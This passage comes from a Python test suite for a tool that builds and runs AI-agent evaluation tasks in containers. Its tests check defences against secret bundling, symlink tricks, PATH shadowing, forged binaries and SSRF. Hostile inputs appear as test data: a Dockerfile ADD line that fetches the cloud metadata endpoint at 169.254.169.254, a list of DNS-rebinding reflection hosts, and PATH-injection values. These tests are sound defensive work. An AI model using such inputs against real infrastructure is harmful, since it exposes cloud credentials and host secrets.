class sdpa_raw(task):
    dtype: dtype

    @override
    def instruction(self) -> str:
        return "nvfp4 raw trail"

    @override
    def build(self) -> harbor:
        box = container(image=image.from_dockerfile(Path({str(raw_df)!r})))
        return harbor(agent=stage(container=box), verifier=stage(container=box))

    @override
    def grade(self, out: Path) -> float:
        return 1.0
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="active line continuation"):
        _ = build_tasks(
            str(raw_task),
            into=tmp_path / "raw_out",
            lint=False,
            dangerously_allow_raw_dockerfile=True,
        )

    emoji_yaml = f"""services:
  db:
    image: "{pinned_image}"
    environment:
      BANNER: "ready \U0001f680"
"""
    canon_doc, _ = validate_compose_manifest(
        emoji_yaml,
        filename="docker-compose.yaml",
        allowed_vars=frozenset(),
    )
    rendered_json = json.dumps(canon_doc, ensure_ascii=False)
    assert "\U0001f680" in rendered_json and "\\ud83d" not in rendered_json

    with pytest.raises(ValueError, match="surrogate"):
        _ = parse_compose_manifest(
            f'services:\n  db:\n    image: "{pinned_image}"\n    command: ["echo", "\\ud800"]\n',
            filename="docker-compose.yaml",
        )

    deep_yaml = (
        "".join(" " * i + f"k{i}:\n" for i in range(60)) + " " * 60 + "leaf: 1\n"
    )
    with pytest.raises(ValueError, match="YAML block nesting cap"):
        _ = parse_compose_manifest(deep_yaml, filename="docker-compose.yaml")

    with pytest.raises(ValueError, match="compact nested YAML sequence"):
        _ = parse_compose_manifest(
            f'services:\n  db:\n    image: "{pinned_image}"\n    command:\n      - - sh\n',
            filename="docker-compose.yaml",
        )
    for bad_scalar in ("0755", "0o755", "0x10", "0b10", "1_000", "+42", ".5", "1e5"):
        with pytest.raises(ValueError, match="ambiguous unquoted YAML numeric"):
            _ = parse_compose_manifest(
                f'services:\n  db:\n    image: "{pinned_image}"\n    environment:\n      K: {bad_scalar}\n',
                filename="docker-compose.yaml",
            )
    with pytest.raises(ValueError, match="positive int|int in 1"):
        _ = validate_compose_manifest(
            f"""services:
  db:
    image: "{pinned_image}"
    deploy:
      resources:
        reservations:
          devices:
            - driver: nvidia
              count: \u0661
              capabilities: [gpu]
""",
            filename="docker-compose.yaml",
            allowed_vars=frozenset(),
        )
    for bad_deploy in (
        'limits:\n          cpus: "1e300"',
        'limits:\n          cpus: "1_0"',
        'limits:\n          memory: "999999999999999999999999G"',
        "reservations:\n          devices:\n            - driver: nvidia\n              count: 99999999999999999999999999\n              capabilities: [gpu]",
    ):
        with pytest.raises(ValueError):
            _ = validate_compose_manifest(
                f'services:\n  db:\n    image: "{pinned_image}"\n    deploy:\n      resources:\n        {bad_deploy}\n',
                filename="docker-compose.yaml",
                allowed_vars=frozenset(),
            )

    flow_doc = parse_compose_manifest(
        f"{{services: {{db: {{image: '{pinned_image}'}}}}}}\n",
        filename="docker-compose.yaml",
    )
    assert "services" in flow_doc
    commented_json = parse_compose_manifest(
        f'{{"services": {{"db": {{"image": "{pinned_image}"}}}}}} # comment\n',
        filename="docker-compose.yaml",
    )
    assert "services" in commented_json
    tab_seq = parse_compose_manifest(
        f'services:\n  db:\n    image: "{pinned_image}"\n    command:\n      -\techo\n',
        filename="docker-compose.yaml",
    )
    assert cast(dict[str, dict[str, object]], tab_seq["services"])["db"]["command"] == [
        "echo"
    ]


def test_build_persists_overrides_isolates_verifier_network_and_excludes_secrets(
    tmp_path: Path,
) -> None:
    project = init_project("sdpa", into=tmp_path)
    pkg = project / "sdpa"
    _ = (pkg / ".env").write_text("SECRET_KEY=do-not-bundle\n", encoding="utf-8")
    _ = (pkg / ".env.local").write_text("LOCAL_SECRET=nope\n", encoding="utf-8")

    built = build_tasks(
        str(pkg / "task.py"),
        into=project / "tasks",
        lint=False,
        overrides=["agent.timeout_sec=123", 'submissions=["kernel.py"]'],
    )
    task_dir = built.written[0]
    bundled_pkg = task_dir / "environment" / "ria" / "src" / "sdpa"
    assert not (bundled_pkg / ".env").exists()
    assert not (bundled_pkg / ".env.local").exists()
    assert not (bundled_pkg / "solve.sh").exists()
    assert not (bundled_pkg / "test").exists()

    parsed_toml = tomllib.loads((task_dir / "task.toml").read_text(encoding="utf-8"))
    verifier_env = cast(dict[str, object], parsed_toml["verifier"]["environment"])
    assert verifier_env["network_mode"] == "no-network"

    test_sh = (task_dir / "tests" / "test.sh").read_text(encoding="utf-8")
    assert test_sh.startswith("#!/bin/bash -p\n")
    assert "\nbuiltin cd /\n" in test_sh
    assert "compgen -A function" in test_sh
    assert "(8#${ria_perm} & 18) == 0" in test_sh

    starter_dir = tmp_path / "starter"
    starter_dir.mkdir()
    _ = (starter_dir / "code.py").write_text("x = 1\n", encoding="utf-8")
    _ = (starter_dir / ".env").write_text("SECRET=do-not-copy\n", encoding="utf-8")
    staged_ctx = tmp_path / "staged_ctx"
    _ = stage_image_steps(
        image.from_base(pinned_image).copy(str(starter_dir), "/home/agent/starter"),
        staged_ctx,
    )
    assert (staged_ctx / "files" / "0_starter" / "code.py").is_file()
    assert not (staged_ctx / "files" / "0_starter" / ".env").exists()
    with pytest.raises(ValueError, match="secret dotenv file refused"):
        _ = stage_image_steps(
            image.from_base(pinned_image).copy(
                str(starter_dir / ".env"), "/home/agent/.env"
            ),
            tmp_path / "staged_ctx_single",
        )

    assert (os.lstat(task_dir / "tests" / "test.sh").st_mode & 0o777) == 0o700

    raw_df = tmp_path / "Dockerfile.raw_hardened"
    _ = raw_df.write_text(
        f"FROM {pinned_image}\nUSER nobody\n",
        encoding="utf-8",
    )
    raw_task_file = tmp_path / "raw_hardened_task.py"
    _ = raw_task_file.write_text(
        f"""from pathlib import Path
from typing import override

from ria import axis, container, harbor, image, stage, task


class mode(axis):
    a = ...


class raw_demo(task):
    mode: mode

    @override
    def instruction(self) -> str:
        return "x"

    @override
    def build(self) -> harbor:
        box = container(image=image.from_dockerfile(Path({str(raw_df)!r})))
        v_box = container(image=image.from_dockerfile(Path({str(raw_df)!r})), cpus=2)
        return harbor(agent=stage(container=box), verifier=stage(container=v_box))
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="dangerously-allow-raw-dockerfile"):
        _ = build_tasks(
            str(raw_task_file),
            into=tmp_path / "raw_denied",
            lint=False,
        )
    raw_built = build_tasks(
        str(raw_task_file),
        into=tmp_path / "raw_allowed",
        lint=False,
        dangerously_allow_raw_dockerfile=True,
    )
    raw_task_dir = raw_built.written[0]
    raw_agent_df = (raw_task_dir / "environment" / "Dockerfile").read_text(
        encoding="utf-8"
    )
    assert "\nUSER root\n" in raw_agent_df
    assert "RUN chmod -R 0700 /ria\n" in raw_agent_df
    assert "RUN chmod 0600 /ria/a.json\n" in raw_agent_df
    assert (raw_task_dir / "environment" / "ria" / "a.json").is_file()
    raw_verifier_df = (raw_task_dir / "tests" / "Dockerfile").read_text(
        encoding="utf-8"
    )
    assert (
        "COPY test.sh /tests/test.sh\nRUN chmod 0700 /tests/test.sh\n"
        in raw_verifier_df
    )

    qa_raw = stage_qa_task(raw_task_dir, tmp_path / "raw_qa_staged")
    qa_raw_df = (qa_raw / "environment" / "Dockerfile").read_text(encoding="utf-8")
    assert "\nUSER root\nCOPY task/ /home/agent/task/\n" in qa_raw_df

    _, loaded_spec = load_task_and_spec(
        f"{bundled_pkg / 'task.py'}:sdpa",
        task_dir / "environment" / "ria" / "nvfp4.json",
    )
    assert loaded_spec.agent.timeout_sec == 123.0
    assert structured_submission_paths(loaded_spec) == ["kernel.py"]

    sidecar_yaml = render_compose(
        {"judge": sidecar(image=image.from_base(pinned_image), ports=[8000])}
    )
    assert "judge:" in sidecar_yaml
    assert "ports:" not in sidecar_yaml
    assert "expose:" not in sidecar_yaml

    host_secret = tmp_path / "secret.txt"
    _ = host_secret.write_text("host-secret", encoding="utf-8")
    os.symlink(host_secret, pkg / "linked.py")
    with pytest.raises(ValueError, match="symlink refused"):
        _ = build_tasks(
            str(pkg / "task.py"),
            into=tmp_path / "out-sym",
            lint=False,
        )


def test_build_blocks_raw_dockerfile_remote_add_even_when_unpinned_allowed(
    tmp_path: Path,
) -> None:
    pkg = tmp_path / "raw_add_pkg"
    ctx = pkg / "ctx"
    ctx.mkdir(parents=True)
    _ = (pkg / "__init__.py").write_text("", encoding="utf-8")
    _ = (ctx / "Dockerfile").write_text(
        f"""FROM {pinned_image}
ADD http://169.254.169.254/latest/meta-data/ /tmp/meta
""",
        encoding="utf-8",
    )
    task_file = pkg / "task.py"
    _ = task_file.write_text(
        """from pathlib import Path
from ria import container, harbor, image, stage, task


class raw_add_task(task):
    def instruction(self) -> str:
        return "implement Blackwell SDPA"

    def build(self) -> harbor:
        box = container(
            image=image.from_dockerfile(Path(__file__).parent / "ctx" / "Dockerfile"),
        )
        return harbor(
            agent=stage(container=box, user="agent", workdir="/home/agent"),
            verifier=stage(container=box, user="root"),
            submissions=["kernel.py"],
        )

    def grade(self, submission: Path) -> float:
        _ = submission
        return 1.0
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="remote ADD"):
        _ = build_tasks(
            str(task_file),
            into=tmp_path / "out",
            lint=False,
            dangerously_allow_raw_dockerfile=True,
            dangerously_allow_unpinned_containers=True,
        )


def test_baked_cli_attestation_metadata_skip_install_and_path_checks(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from ria.agy_oauth import (
        parse_expected_agy_binary_sha256,
        render_pre_upload_agy_attest_command,
    )
    from ria.fs import load_task_toml
    from ria.run import append_agent_attestation_to_dockerfile
    from ria.validate import validate_agent_dockerfile_env_keys

    project = init_project("sdpa", into=tmp_path)
    no_meta_task = write_minimal_task(
        project,
        "no_meta",
        include_baked_agents=False,
    )
    baked_task = write_minimal_task(
        project,
        "with_meta",
        include_baked_agents=True,
    )

    fake_home = tmp_path / "home_attest"
    tok = fake_home / ".gemini" / "antigravity-cli" / "antigravity-oauth-token"
    tok.parent.mkdir(parents=True)
    _ = tok.write_text(
        '{"auth_method": "consumer", "token": {"refresh_token": "dummy-refresh"}}\n',
        encoding="utf-8",
    )
    tok.chmod(0o600)
    monkeypatch.setenv("HOME", str(fake_home))
    monkeypatch.setenv("EXPERIENTIAL_LABS_TOKEN", "dummy-exp-token")

    for preset_name in ("claude", "codex", "agy", "deepseek"):
        with pytest.raises(
            ValueError, match="requires baked \\[metadata.ria\\].agents"
        ):
            _ = run_task(
                no_meta_task,
                agent=preset_name,
                dry_run=True,
                root=project,
            )

    _ = (project / "ria.toml").write_text(
        """[agent.cc_noskip]
agent = "claude-code"
model = "anthropic/claude-opus-5-5"

[agent.cx_noskip]
agent = "codex"
model = "openai/gpt-6.2-sol"
""",
        encoding="utf-8",
    )
    for preset_name in ("cc_noskip", "cx_noskip"):
        with pytest.raises(ValueError, match="skip_install"):
            _ = run_task(
                baked_task,
                agent=preset_name,
                dry_run=True,
                root=project,
            )

    with pytest.raises(ValueError, match="invalid metadata.ria.agents"):
        _ = parse_baked_agent_specs(["evil-agent@1.0.0"])
    with pytest.raises(ValueError, match="duplicate agent"):
        _ = parse_baked_agent_specs(["codex@0.172.0", "codex@0.172.0"])
    with pytest.raises(ValueError, match="cannot declare a version"):
        _ = parse_baked_agent_specs(["terminus-2@1.0.0"])
    with pytest.raises(ValueError, match="must pin a version"):
        _ = parse_baked_agent_specs(["codex"])

    validate_agent_dockerfile_env_keys(
        f'FROM {pinned_image}\nENV PATH="/opt/ria/bin:/usr/local/cuda/bin:${{PATH}}"\nARG PATH\n',
        label="environment/Dockerfile",
    )
    for bad_path in (
        'ENV PATH="/tmp/shadow:${PATH}"',
        'ENV PATH=".:/usr/local/bin"',
        'ENV PATH=":/usr/local/bin"',
        'ENV PATH="/home/agent/bin:${PATH}"',
        'ENV PATH="/opt/../tmp/evil:${PATH}"',
    ):
        with pytest.raises(ValueError, match="PATH"):
            validate_agent_dockerfile_env_keys(
                f"FROM {pinned_image}\n{bad_path}\n",
                label="environment/Dockerfile",
            )

    orig_df = (baked_task / "environment" / "Dockerfile").read_text(encoding="utf-8")
    staged_copy = tmp_path / "staged_attest"
    _ = shutil.copytree(baked_task, staged_copy)
    append_agent_attestation_to_dockerfile(
        staged_copy,
        task_toml=load_task_toml(staged_copy),
        preset=agent_preset(
            agent="codex",
            model="openai/gpt-6.2-sol",
            kwargs={"skip_install": True},
        ),
    )
    updated_df = (staged_copy / "environment" / "Dockerfile").read_text(
        encoding="utf-8"
    )
    assert 'USER root\nRUN ["/bin/sh", "-ec",' in updated_df
    assert codex_binary_sha256["x86_64"] in updated_df
    assert ".nvm/nvm.sh" in updated_df
    assert (baked_task / "environment" / "Dockerfile").read_text(
        encoding="utf-8"
    ) == orig_df

    raw_map = ",".join(
        f"{arch}:{libc}={sha}"
        for (arch, libc), sha in antigravity_binary_sha256.items()
    )
    parsed_map = parse_expected_agy_binary_sha256(raw_map)
    assert parsed_map == antigravity_binary_sha256
    pre_cmd = render_pre_upload_agy_attest_command(
        parsed_map, remote_home="/home/agent"
    )
    assert antigravity_binary_sha256[("x86_64", "glibc")] in pre_cmd
    assert "/home/agent/.local/bin/agy" in pre_cmd


def test_attestation_scripts_enforce_set_e_on_every_check(tmp_path: Path) -> None:
    clean_agy = run_attest_shell_harness(
        tmp_path / "clean_agy",
        target_agent=agent_name.antigravity_cli,
        bin_name="agy",
    )
    assert clean_agy.returncode == 0, clean_agy.stderr

    forged_agy = run_attest_shell_harness(
        tmp_path / "forged_agy",
        target_agent=agent_name.antigravity_cli,
        bin_name="agy",
        forged_home_file=".local/bin/agy",
    )
    assert forged_agy.returncode != 0

    forged_claude = run_attest_shell_harness(
        tmp_path / "forged_claude",
        target_agent=agent_name.claude_code,
        bin_name="claude",
        forged_home_file=".local/bin/claude",
    )
    assert forged_claude.returncode != 0

    forged_nvm = run_attest_shell_harness(
        tmp_path / "forged_nvm",
        target_agent=agent_name.codex,
        bin_name="codex",
        forged_home_file=".nvm/nvm.sh",
    )
    assert forged_nvm.returncode != 0

    world_writable_bin = run_attest_shell_harness(
        tmp_path / "ww_bin",
        target_agent=agent_name.antigravity_cli,
        bin_name="agy",
        bin_stat_meta="0 0 777 1",
    )
    assert world_writable_bin.returncode != 0

    agent_owned_bin = run_attest_shell_harness(
        tmp_path / "owned_bin",
        target_agent=agent_name.antigravity_cli,
        bin_name="agy",
        bin_stat_meta="1000 0 755 1",
    )
    assert agent_owned_bin.returncode != 0

    uid_zero_agent = run_attest_shell_harness(
        tmp_path / "uid0_agent",
        target_agent=agent_name.claude_code,
        bin_name="claude",
        agent_uid=0,
    )
    assert uid_zero_agent.returncode != 0

    path_shadow = run_attest_shell_harness(
        tmp_path / "path_shadow",
        target_agent=agent_name.claude_code,
        bin_name="claude",
        shadow_bin_in_path=True,
    )
    assert path_shadow.returncode != 0

    clean_pre_upload = run_pre_upload_agy_shell_harness(tmp_path / "pre_clean")
    assert clean_pre_upload.returncode == 0, clean_pre_upload.stderr

    forged_pre_upload = run_pre_upload_agy_shell_harness(
        tmp_path / "pre_forged",
        forged_local_agy=True,
    )
    assert forged_pre_upload.returncode != 0

    ww_pre_upload = run_pre_upload_agy_shell_harness(
        tmp_path / "pre_ww",
        bin_stat_meta="0 0 777 1",
    )
    assert ww_pre_upload.returncode != 0

    owned_pre_upload = run_pre_upload_agy_shell_harness(
        tmp_path / "pre_owned",
        bin_stat_meta="1000 0 755 1",
    )
    assert owned_pre_upload.returncode != 0


def test_allowed_hosts_dns_multistep_verifier_env_and_modal_root_agent_user(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import socket

    for reflection_host in (
        "169.254.169.254.nip.io",
        "*.169.254.169.254.nip.io",
        "127.0.0.1.sslip.io",
        "api.xip.io",
        "localtest.me",
        "*.lvh.me",
        "sub.vcap.me",
    ):
        with pytest.raises(ValidationError):
            _ = setup_config(hosts=[reflection_host])

    project = init_project("sdpa", into=tmp_path)
    dns_task = write_minimal_task(project, "dns_check")
    toml_p = dns_task / "task.toml"
    _ = toml_p.write_text(
        toml_p.read_text(encoding="utf-8").replace(
            'network_mode = "no-network"\nworkdir = "/home/agent"',
            'network_mode = "allowlist"\nallowed_hosts = ["meta-test.example"]\nworkdir = "/home/agent"',
            1,
        ),
        encoding="utf-8",
    )

    def fake_imds_dns(
        host: str, port: object
    ) -> list[
        tuple[socket.AddressFamily, socket.SocketKind, int, str, tuple[str, int]]
    ]:
        _ = (host, port)
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("169.254.169.254", 0))]

    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        fake_imds_dns,
    )
    monkeypatch.setattr("ria.run.shutil.which", fake_which)
    with pytest.raises(ValueError, match="non-global IP"):
        _ = run_task(
            dns_task,
            agent="oracle",
            dry_run=False,
        )

    preset_imds = agent_preset(agent="oracle", allow_hosts=("meta-preset.example",))
    with pytest.raises(ValueError, match="non-global IP"):
        _ = build_harbor_command(
            dns_task,
            tmp_path / "job_preset_imds",
            preset_imds,
            env_backend="docker",
            model=None,
            effort=None,
            lookup_env={},
            resolve_endpoints=True,
        )

    def fake_nxdomain(host: str, port: object) -> list[object]:
        _ = (host, port)
        raise socket.gaierror("nxdomain")

    monkeypatch.setattr(
        socket,
        "getaddrinfo",
        fake_nxdomain,
    )
    wildcard_preset = agent_preset(
        agent="oracle", allow_hosts=("*.googleapis.example",)
    )
    cmd_wc, _, _ = build_harbor_command(
        dns_task,
        tmp_path / "job_wc_ok",
        wildcard_preset,
        env_backend="docker",
        model=None,
        effort=None,
        lookup_env={},
        resolve_endpoints=True,
    )
    assert "--allow-agent-host" in cmd_wc

    ms_task = write_minimal_task(project, "ms_shared_step")
    ms_toml = ms_task / "task.toml"
    _ = ms_toml.write_text(
        ms_toml.read_text(encoding="utf-8")
        + """
[verifier.env]
JUDGE_SECRET = "${JUDGE_KEY}"

[[steps]]
[steps.verifier]
environment_mode = "shared"
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="not 'separate'"):
        _ = run_task(
            ms_task,
            agent="oracle",
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
        )

    no_agent_task = write_minimal_task(project, "modal_no_agent")
    na_toml = no_agent_task / "task.toml"
    na_text = na_toml.read_text(encoding="utf-8")
    _ = na_toml.write_text(
        na_text.replace(
            '[agent]\nuser = "agent"\ntimeout_sec = 600.0\nnetwork_mode = "no-network"\n',
            "",
        ),
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="required \\[agent\\] table"):
        _ = run_task(
            no_agent_task,
            agent="oracle",
            env="modal",
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
        )

    no_user_task = write_minimal_task(project, "modal_no_user")
    nu_toml = no_user_task / "task.toml"
    _ = nu_toml.write_text(
        nu_toml.read_text(encoding="utf-8").replace('user = "agent"\n', ""),
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="agent\\.user is required on -e modal"):
        _ = run_task(
            no_user_task,
            agent="oracle",
            env="modal",
            dry_run=True,
            dangerously_allow_vanilla_tasks=True,
        )


def test_agy_oauth_identity_custody_cleanup_order_and_empty_metadata_ria(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import asyncio
    import shlex
    import types
    from collections.abc import Callable, Coroutine

    from ria.agy_oauth import (
        build_antigravity_oauth_cls,
        no_python_sentinel,
        read_attr,
        render_pinned_token_action_command,
        render_pre_upload_agy_attest_command,
        root_safe_path_prefix,
        validate_remote_agent_identity,
    )
    from ria.validate import collect_strict_task_violations

    assert validate_remote_agent_identity(0, "1000\t1000\t/home/agent\n") == (
        1000,
        1000,
        "/home/agent",
    )
    for bad_rc, bad_out in (
        (1, "1000\t1000\t/home/agent\n"),
        (0, "0\t1000\t/home/agent\n"),
        (0, "1000\t0\t/home/agent\n"),
        (0, "500\t1000\t/home/agent\n"),
        (0, "65534\t65534\t/home/agent\n"),
        (0, "1000\t1000\t/\n"),
        (0, "1000\t1000\t/home/../etc\n"),
        (0, "1000\t1000\t/home/agent/\n"),
        (0, "1000\t1000\t/home/agent\n/etc\n"),
        (0, "1000\t1000\t/home/agent\x1b[31m\n"),
    ):
        with pytest.raises(ValueError):
            _ = validate_remote_agent_identity(bad_rc, bad_out)

    pre_attest = render_pre_upload_agy_attest_command(
        antigravity_binary_sha256, remote_home="/home/agent"
    )
    assert pre_attest.startswith(root_safe_path_prefix)

    victim_dir = (tmp_path / "victim_etc").resolve()
    victim_dir.mkdir(mode=0o700)
    victim_tok = victim_dir / "antigravity-oauth-token"
    _ = victim_tok.write_text("keep-victim\n", encoding="utf-8")
    sym_home = (tmp_path / "sym_home").resolve()
    (sym_home / ".gemini").mkdir(parents=True)
    os.symlink(victim_dir, sym_home / ".gemini" / "antigravity-cli")
    cleanup_cmd = render_pinned_token_action_command(
        str(sym_home),
        uid=os.getuid(),
        gid=os.getgid(),
        action="cleanup",
    )
    assert cleanup_cmd.startswith(root_safe_path_prefix)
    assert "/usr/local/bin/python3" in cleanup_cmd
    assert no_python_sentinel in cleanup_cmd
    py_suffix = cleanup_cmd.split('"$py" -I -c ', 1)[1]
    cleanup_proc = subprocess.run(
        ["/bin/sh", "-c", f"{shlex.quote(sys.executable)} -I -c {py_suffix}"],
        check=False,
        capture_output=True,
        text=True,
    )
    assert cleanup_proc.returncode != 0
    assert victim_tok.read_text(encoding="utf-8") == "keep-victim\n"

    real_home = (tmp_path / "real_home").resolve()
    tok_dir = real_home / ".gemini" / "antigravity-cli"
    tok_dir.mkdir(parents=True)
    tok_dir.chmod(0o700)
    real_tok = tok_dir / "antigravity-oauth-token"
    _ = real_tok.write_text("secret-token\n", encoding="utf-8")
    real_cleanup = render_pinned_token_action_command(
        str(real_home),
        uid=os.getuid(),
        gid=os.getgid(),
        action="cleanup",
    )
    real_py_suffix = real_cleanup.split('"$py" -I -c ', 1)[1]
    real_proc = subprocess.run(
        ["/bin/sh", "-c", f"{shlex.quote(sys.executable)} -I -c {real_py_suffix}"],
        check=False,
        capture_output=True,
        text=True,
    )
    assert real_proc.returncode == 0
    assert not real_tok.exists()

    events: list[tuple[str, str]] = []

    class fake_res:
        def __init__(
            self,
            return_code: int = 0,
            stdout: str = "",
        ) -> None:
            self.return_code: int = return_code
            self.stdout: str = stdout

    class fake_logger:
        def debug(self, msg: str) -> None:
            _ = msg

    class fake_options:
        reasoning_effort: str | None = None

    class fake_env:
        async def upload_file(
            self,
            src: Path,
            dst: str,
        ) -> None:
            _ = src
            events.append(("upload", dst))

    def parse_model_name(self: object, name: str) -> tuple[str | None, str | None]:
        _ = self
        prov, _, mod = name.partition("/")
        return prov, mod

    def forwarded_cli_env(self: object) -> dict[str, str]:
        _ = self
        return {}

    def build_register_skills_command(self: object) -> str | None:
        _ = self
        return None

    def build_settings_command(
        self: object,
        model: str | None,
        *,
        register_model: bool = False,
        activate_mcp: bool = False,
    ) -> str:
        _ = (self, model, register_model, activate_mcp)
        return "true settings"

    def parse_known_models(self: object, stdout: str) -> list[str]:
        _ = (self, stdout)
        return ["gemini-3-flash"]

    def model_is_known(
        self: object,
        model: str,
        known: list[str],
    ) -> bool:
        _ = self
        return model in known

    def build_cli_flags(self: object) -> str:
        _ = self
        return ""

    def build_collect_trajectory_command(self: object, *, scoped: bool) -> str:
        _ = (self, scoped)
        return "COLLECT_TRAJECTORY"

    async def exec_as_agent(
        self: object,
        environment: object,
        *,
        command: str,
        env: object = None,
        timeout_sec: object = None,
    ) -> fake_res:
        _ = (self, environment, env, timeout_sec)
        events.append(("agent", command))
        if '"$(id -u)"' in command:
            return fake_res(0, "1000\t1000\t/home/agent\n")
        return fake_res(0, "")

    async def exec_as_root(
        self: object,
        environment: object,
        *,
        command: str,
    ) -> fake_res:
        _ = (self, environment)
        events.append(("root", command))
        if "sys.exit(0)" in command:
            return fake_res(0, f"{no_python_sentinel}\n")
        return fake_res(0, "")

    fake_base = type(
        "fake_base",
        (),
        {
            "model_name": "gemini/gemini-3-flash",
            "skip_model_parsing": False,
            "logger": fake_logger(),
            "options": fake_options(),
            "build_cli_flags": build_cli_flags,
            "exec_as_agent": exec_as_agent,
            "exec_as_root": exec_as_root,
            "_parse_model_name": parse_model_name,
            "_forwarded_cli_env": forwarded_cli_env,
            "_build_register_skills_command": build_register_skills_command,
            "_build_settings_command": build_settings_command,
            "_parse_known_models": parse_known_models,
            "_model_is_known": model_is_known,
            "_build_collect_trajectory_command": build_collect_trajectory_command,
            "_MODEL_LIST_TIMEOUT_SEC": 5,
            "_PRINT_TIMEOUT": 60,
            "_STDERR_LOG_FILENAME": "stderr.log",
            "_STREAM_LOG_FILENAME": "stream.log",
            "_STDERR_REPLAY_BYTES": 1024,
            "_RUN_MARKER": "/tmp/run.marker",
        },
    )

    def identity(val: object) -> object:
        return val

    fake_auth = types.ModuleType("harbor.agents.agent_auth_resolution")
    fake_auth.__dict__["without_inferred_endpoint"] = identity
    fake_agy = types.ModuleType("harbor.agents.installed.antigravity_cli")
    fake_agy.__dict__["AntigravityCli"] = fake_base
    fake_base_mod = types.ModuleType("harbor.agents.installed.base")
    fake_base_mod.__dict__["with_prompt_template"] = identity

    monkeypatch.setitem(
        sys.modules,
        "harbor.agents.agent_auth_resolution",
        fake_auth,
    )
    monkeypatch.setitem(
        sys.modules,
        "harbor.agents.installed.antigravity_cli",
        fake_agy,
    )
    monkeypatch.setitem(
        sys.modules,
        "harbor.agents.installed.base",
        fake_base_mod,
    )
    build_antigravity_oauth_cls.cache_clear()

    host_tok = tmp_path / "host_oauth_tok"
    _ = host_tok.write_text('{"token":{}}\n', encoding="utf-8")
    monkeypatch.setenv("RIA_AGY_OAUTH_TOKEN_PATH", str(host_tok))
    monkeypatch.setenv(
        "RIA_AGY_BINARY_SHA256",
        ",".join(
            f"{arch}:{libc}={sha}"
            for (arch, libc), sha in antigravity_binary_sha256.items()
        ),
    )

    oauth_cls = build_antigravity_oauth_cls()
    inst = cast(object, oauth_cls())
    run_coro = cast(
        Callable[[str, object, object], Coroutine[object, object, None]],
        read_attr(inst, "run"),
    )
    asyncio.run(
        run_coro(
            "solve task",
            fake_env(),
            object(),
        )
    )

    root_cmds = commands_for_role(events, "root")
    assert root_cmds
    assert all(cmd.startswith(root_safe_path_prefix) for cmd in root_cmds)
    assert not any("rm -f" in cmd for cmd in root_cmds)
    agent_cmds = commands_for_role(events, "agent")
    assert any("/usr/local/bin/agy models" in cmd for cmd in agent_cmds)
    assert any(
        "/usr/local/bin/agy --dangerously-skip-permissions" in cmd for cmd in agent_cmds
    )
    assert not any("$HOME/.local/bin/agy" in cmd for cmd in agent_cmds)

    cleanup_idx = next(
        idx
        for idx, (role, cmd) in enumerate(events)
        if role == "agent"
        and "rm -f -- /home/agent/.gemini/antigravity-cli/antigravity-oauth-token"
        in cmd
    )
    collect_idx = next(
        idx
        for idx, (role, cmd) in enumerate(events)
        if role == "agent" and cmd == "COLLECT_TRAJECTORY"
    )
    assert cleanup_idx < collect_idx

    build_antigravity_oauth_cls.cache_clear()

    project = init_project("sdpa", into=tmp_path)
    empty_ria_task = write_minimal_task(
        project,
        "empty_meta_ria",
        include_baked_agents=False,
    )
    toml_path = empty_ria_task / "task.toml"
    _ = toml_path.write_text(
        toml_path.read_text(encoding="utf-8") + "\n[metadata.ria]\n",
        encoding="utf-8",
    )
    violations = collect_strict_task_violations(
        empty_ria_task, tomllib.loads(toml_path.read_text(encoding="utf-8"))
    )
    assert any("[metadata.ria] must specify 'agents'" in v for v in violations)


def test_agy_consumer_oauth_validation_conflicts_and_private_staging(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    task_dir = built.written[0]

    empty_home = tmp_path / "empty_home"
    empty_home.mkdir()
    monkeypatch.setenv("HOME", str(empty_home))
    with pytest.raises(ValueError, match="AGY_CLI_FORCE_FILE_TOKEN_STORAGE=1 agy"):
        _ = run_task(
            task_dir,
            agent="agy",
            dry_run=True,
            root=project,
        )

    token_dir = tmp_path / "tok_home" / ".gemini" / "antigravity-cli"
    token_dir.mkdir(parents=True)
    secret_sentinel = "SECRET-OAUTH-REFRESH-SENTINEL-9999"
    valid_token = token_dir / "antigravity-oauth-token"
    _ = valid_token.write_text(
        json.dumps(
            {
                "auth_method": "consumer",
                "token": {
                    "access_token": "dummy-access",
                    "refresh_token": secret_sentinel,
                },
            }
        ),
        encoding="utf-8",
    )
    valid_token.chmod(0o600)

    sym_token = token_dir / "sym-token"
    os.symlink(valid_token, sym_token)
    _ = (project / "ria.toml").write_text(
        f"""[agent.agy_sym]
agent = "antigravity-cli"
model = "google/gemini-4-neon"
env = {{ AGY_OAUTH_TOKEN_PATH = "{sym_token}" }}
kwargs = {{ skip_install = true }}

[agent.agy_trav]
agent = "antigravity-cli"
model = "google/gemini-4-neon"
env = {{ AGY_OAUTH_TOKEN_PATH = "{token_dir}/../antigravity-cli/antigravity-oauth-token" }}
kwargs = {{ skip_install = true }}

[agent.agy_custom]
agent = "antigravity-cli"
model = "google/gemini-4-neon"
env = {{ AGY_OAUTH_TOKEN_PATH = "{valid_token}" }}
kwargs = {{ skip_install = true }}
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="symlink refused"):
        _ = run_task(
            task_dir,
            agent="agy_sym",
            dry_run=True,
            root=project,
        )
    with pytest.raises(ValueError, match="invalid AGY_OAUTH_TOKEN_PATH"):
        _ = run_task(
            task_dir,
            agent="agy_trav",
            dry_run=True,
            root=project,
        )

    actual_uid = os.lstat(valid_token).st_uid
    foreign_euid = 0 if actual_uid != 0 else 1000
    monkeypatch.setattr(
        os,
        "geteuid",
        lambda: foreign_euid,
    )
    with pytest.raises(ValueError, match="untrusted"):
        _ = run_task(
            task_dir,
            agent="agy_custom",
            dry_run=True,
